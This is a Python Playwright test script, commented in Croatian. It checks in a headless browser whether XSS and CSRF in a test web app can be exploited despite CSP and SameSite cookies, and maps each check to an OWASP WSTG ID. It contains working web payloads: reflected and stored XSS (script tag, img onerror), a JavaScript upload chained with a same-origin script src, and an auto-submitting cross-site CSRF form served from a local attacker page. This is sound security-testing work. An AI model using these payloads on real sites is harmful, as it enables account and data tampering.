"""Testovi u stvarnom pregledniku (headless Chromium): je li XSS ili CSRF iskoristiv
uz zaštite preglednika (CSP iz nginxa, SameSite kolačić). Pokreće ga preglednik.sh.

Ispisuje markdown retke tablice i sprema JSON u izlazni direktorij.
"""
import json
import os
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from playwright.sync_api import sync_playwright

BASE = "https://nginx"
NAPADAC = "http://napadac:8000"                 # drugo sjedište (site) od https://nginx
OUT = sys.argv[1]
PASS = {u: os.environ[f"SEED_{u.upper()}_PASSWORD"] for u in ("voditelj", "klijent1")}
results = []


def record(test_id, wstg, opis, izvedeno, izvrseno, csp, napomena=""):
    results.append({"id": test_id, "wstg": wstg, "opis": opis, "u_kodu": izvedeno,
                    "u_pregledniku": izvrseno, "csp_blokirao": csp, "napomena": napomena})


class Napadac(BaseHTTPRequestHandler):
    page = b""

    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(Napadac.page)

    def log_message(self, *args):
        pass


def login(browser, user):
    ctx = browser.new_context(ignore_https_errors=True)
    page = ctx.new_page()
    page.goto(f"{BASE}/prijava")
    page.fill("input[name=username]", user)
    page.fill("input[name=password]", PASS[user])
    page.click("form.card button[type=submit]")
    page.wait_for_url("**/projekti")
    return ctx, page


def watch(page):
    """Prati poruke konzole o CSP-u za stranicu."""
    msgs = []
    page.on("console", lambda m: msgs.append(m.text) if "Content Security Policy" in m.text else None)
    return msgs


def marker(page):
    return page.evaluate("document.body.dataset.xss || null")


def set_description(page, project_id, description, name=None):
    page.goto(f"{BASE}/projekti/{project_id}/uredi")
    if name is not None:
        page.fill("input[name=name]", name)
    page.fill("textarea[name=description]", description)
    page.click("form.card button[type=submit]")
    page.wait_for_load_state()


def main():
    # stranica "napadača" u izoliranom testnom kontejneru, dostupna pregledniku kao http://napadac
    server = ThreadingHTTPServer(("0.0.0.0", 8000), Napadac)  # nosec B104
    threading.Thread(target=server.serve_forever, daemon=True).start()

    with sync_playwright() as p:
        browser = p.chromium.launch()
        vctx, voditelj = login(browser, "voditelj")
        kctx, klijent = login(browser, "klijent1")

        # P-01 reflektirani XSS u pretrazi
        msgs = watch(klijent)
        # bez navodnika: u v1 apostrof ruši SQL upit pretrage (greška 1)
        payload = "<script>document.body.dataset.xss=String.fromCharCode(80,48,49)</script>"
        klijent.goto(f"{BASE}/projekti/pretraga?q=" + payload.replace("#", "%23"))
        # u kodu = payload je u DOM-u postao element (a ne escapirani tekst)
        u_kodu = klijent.evaluate("!!document.querySelector('h2 script')")
        record("P-01", "WSTG-INPV-01", "reflektirani XSS u pretrazi (<script>)",
               u_kodu, marker(klijent) == "P01", bool(msgs))

        # P-02 pohranjeni XSS u opisu (inline on* atribut)
        payload = "<img src=x onerror=\"document.body.dataset.xss='P02'\">"
        set_description(voditelj, 1, payload)
        msgs = watch(klijent)
        klijent.goto(f"{BASE}/projekti/1")
        u_kodu = klijent.evaluate("!!document.querySelector('.description img[onerror]')")
        record("P-02", "WSTG-INPV-02", "pohranjeni XSS u opisu projekta (onerror)",
               u_kodu, marker(klijent) == "P02", bool(msgs))

        # P-03 lanac: JS učitan kroz upload + <script src> u opisu (prolazi script-src 'self')
        js = "document.body.dataset.xss='P03';"
        klijent.goto(f"{BASE}/projekti/1")
        klijent.set_input_files("input[name=file]", files=[
            {"name": "napad-p03.js", "mimeType": "application/javascript", "buffer": js.encode()}])
        klijent.click("form[enctype] button[type=submit]")
        klijent.wait_for_load_state()
        upload_ok = "napad-p03.js" in klijent.content()
        set_description(voditelj, 1, '<script src="/static/uploads/napad-p03.js"></script>')
        msgs = watch(klijent)
        klijent.goto(f"{BASE}/projekti/1")
        klijent.wait_for_timeout(500)
        u_kodu = upload_ok and klijent.evaluate(
            "!!document.querySelector('.description script[src=\"/static/uploads/napad-p03.js\"]')")
        record("P-03", "WSTG-INPV-02, WSTG-BUSL-09",
               "XSS + upload JS-a: <script src> s istog izvora", u_kodu,
               marker(klijent) == "P03", bool(msgs),
               "upload JS-a prihvaćen" if upload_ok else "upload JS-a odbijen")

        # P-04 CSRF s tuđeg sjedišta: automatski POST forme dok je voditelj prijavljen
        voditelj.goto(f"{BASE}/projekti/1/uredi")
        client_id = voditelj.input_value("select[name=client_id]")
        manager_id = voditelj.input_value("select[name=manager_id]")
        Napadac.page = f"""<!DOCTYPE html><html><body>
<form id="f" method="post" action="{BASE}/projekti/1/uredi">
<input name="name" value="CSRF-P04"><input name="description" value="izmijenjeno CSRF-om">
<input name="client_id" value="{client_id}"><input name="manager_id" value="{manager_id}">
</form><script>document.getElementById('f').submit()</script></body></html>""".encode()
        attack = vctx.new_page()
        attack.goto(f"{NAPADAC}/csrf.html")
        attack.wait_for_load_state()
        attack.wait_for_timeout(1000)
        landed = attack.url
        heading = attack.evaluate("(document.querySelector('h1') || {}).textContent || ''")
        voditelj.goto(f"{BASE}/projekti/1")
        izmijenjen = "CSRF-P04" in voditelj.content()
        cookie = next(c for c in vctx.cookies() if c["name"] == "session")
        record("P-04", "WSTG-SESS-05", "CSRF: forma s drugog sjedišta (http://napadac)",
               None, izmijenjen, False,
               f"kolačić SameSite={cookie['sameSite']}; preglednik završio na "
               f"{landed.replace(BASE, '')} ({heading.strip()})")
        browser.close()
    server.shutdown()

    with open(os.path.join(OUT, "preglednik.json"), "w", encoding="utf-8") as f:
        json.dump(results, f, ensure_ascii=False, indent=1)
    da = {True: "da", False: "ne", None: "vidi ručni test"}
    print("| ID | WSTG | Napad u pregledniku | Ranjivost u kodu | Izvršeno u pregledniku | CSP blokirao | Napomena |")
    print("|---|---|---|---|---|---|---|")
    for r in results:
        print(f"| {r['id']} | {r['wstg']} | {r['opis']} | {da[r['u_kodu']]} | "
              f"{da[r['u_pregledniku']]} | {da[r['csp_blokirao']]} | {r['napomena']} |")


if __name__ == "__main__":
    main()
